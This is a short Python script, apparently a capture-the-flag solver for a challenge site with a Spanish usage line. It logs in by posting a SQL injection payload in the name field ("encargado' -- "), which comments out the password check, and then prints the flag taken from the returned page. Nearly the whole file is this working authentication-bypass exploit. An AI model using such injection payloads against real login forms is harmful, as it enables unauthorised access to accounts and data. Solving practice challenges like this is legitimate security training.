#!/usr/bin/env python3
"""Uso: python3 solve.py http://direccion-del-reto"""
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

# "/" leads to "/login" on its own; the comment (--) removes the password check.
login = browser.open(base + "/", timeout=15).geturl()
form = urllib.parse.urlencode({"name": "encargado' -- ", "password": ""}).encode()
page = browser.open(login, form, timeout=15).read().decode()
print(re.search(r"<code>(.+?)</code>", page)[1])
